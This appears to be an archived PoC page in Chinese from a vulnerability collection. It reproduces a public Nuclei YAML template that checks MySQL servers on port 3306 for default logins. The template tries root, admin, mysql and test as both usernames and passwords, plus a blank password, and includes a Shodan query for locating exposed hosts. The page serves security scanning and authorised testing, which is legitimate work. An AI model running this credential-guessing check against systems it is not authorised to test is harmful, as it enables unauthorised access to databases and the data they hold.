---
title: 'mysql-default-login: MySQL - Default Login'
cve: ''
severity: 高危
type: ''
vendor: oracle
product: mysql
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/javascript/default-logins/mysql-default-login.yaml
biupoc_url: https://poc.biu.life/ti/D27FgTMGuDTjcm2zbp7Ji2tw7KBmxg5GyXmRU3m-hl0l1gxh_60-FJf6GfHT5GVH1UBZY6D7IugfnH0
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/javascript/default-logins/mysql-default-login.yaml
- https://www.devart.com/dbforge/mysql/studio/default-password-and-username.html
- https://dbschema.com/blog/mysql/default-username-password/
- https://github.com/danielmiessler/SecLists/blob/master/Passwords/Default-Credentials/mysql-betterdefaultpasslist.txt
- https://dev.mysql.com/doc/en/default-privileges.html
- https://tableplus.com/blog/2018/11/what-is-the-default-username-password-in-mysql.html
- https://github.com/gauravnarwani97/MySQL-default-credentials/blob/master/default_db_credentials1.txt
- https://www.192-168-1-1-ip.co/router/mysql/mysql/15978/
- https://dev.mysql.com/doc/en/resetting-permissions.html
---

# mysql-default-login: MySQL - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/D27FgTMGuDTjcm2zbp7Ji2tw7KBmxg5GyXmRU3m-hl0l1gxh_60-FJf6GfHT5GVH1UBZY6D7IugfnH0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：mysql
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A MySQL service was accessed with easily guessed credentials.

## PoC

```yaml
id: mysql-default-login

info:
  name: MySQL - Default Login
  author: DhiyaneshDk,pussycat0x,ritikchaddha
  severity: high
  description: |
    A MySQL service was accessed with easily guessed credentials.
  metadata:
    verified: true
    max-request: 21
    shodan-query: "port:3306"
  tags: js,mysql,default-login,network,fuzz,enum,vuln

javascript:
  - pre-condition: |
      isPortOpen(Host,Port);
    code: |
      var m = require("nuclei/mysql");
      var c = m.MySQLClient();
      c.Connect(Host,Port,User,Pass)

    args:
      Host: "{{Host}}"
      Port: "3306"
      User: "{{usernames}}"
      Pass: "{{passwords}}"

    payloads:
      usernames:
        - root
        - admin
        - mysql
        - test
      passwords:
        - root
        - admin
        - mysql
        - test
        -
    attack: clusterbomb

    matchers:
      - type: dsl
        dsl:
          - "response == true"
          - "success == true"
        condition: and
# digest: 4a0a0047304502202e60c03105cba531fe84fd491ad25fc7cc97070adc3a43865bad78e1ba274f7d022100f26af1d4d6e117ac8cbe021961ba09bf1c3c29c18ee17d8e4d378d0ac634fd24:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_mysql-default-login-mysql-default-login.yaml`](../../pocs/2025/2025_mysql-default-login-mysql-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/javascript/default-logins/mysql-default-login.yaml
- https://www.devart.com/dbforge/mysql/studio/default-password-and-username.html
- https://dbschema.com/blog/mysql/default-username-password/
- https://github.com/danielmiessler/SecLists/blob/master/Passwords/Default-Credentials/mysql-betterdefaultpasslist.txt
- https://dev.mysql.com/doc/en/default-privileges.html
- https://tableplus.com/blog/2018/11/what-is-the-default-username-password-in-mysql.html
- https://github.com/gauravnarwani97/MySQL-default-credentials/blob/master/default_db_credentials1.txt
- https://www.192-168-1-1-ip.co/router/mysql/mysql/15978/
- https://dev.mysql.com/doc/en/resetting-permissions.html
